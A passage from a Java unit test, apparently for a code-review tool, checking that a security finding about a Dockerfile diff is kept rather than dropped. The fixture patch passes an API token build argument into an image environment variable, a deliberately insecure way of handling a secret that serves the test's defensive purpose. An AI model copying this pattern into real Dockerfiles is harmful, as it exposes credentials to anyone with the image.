        @@ -1,3 +1,6 @@
        +FROM alpine:3.20
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM debian:bookworm-slim
         RUN echo one
         RUN echo two
        """;
    var named = new ArrayList<>(head);
    named.set(0, "FROM alpine:3.20 AS build");
    var namedPatch = patch.replace("+FROM alpine:3.20\n", "+FROM alpine:3.20 AS build\n");
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", namedPatch, named, reads)));
    assertKept(finding, added("Dockerfile", head.toArray(String[]::new)));
  }
}
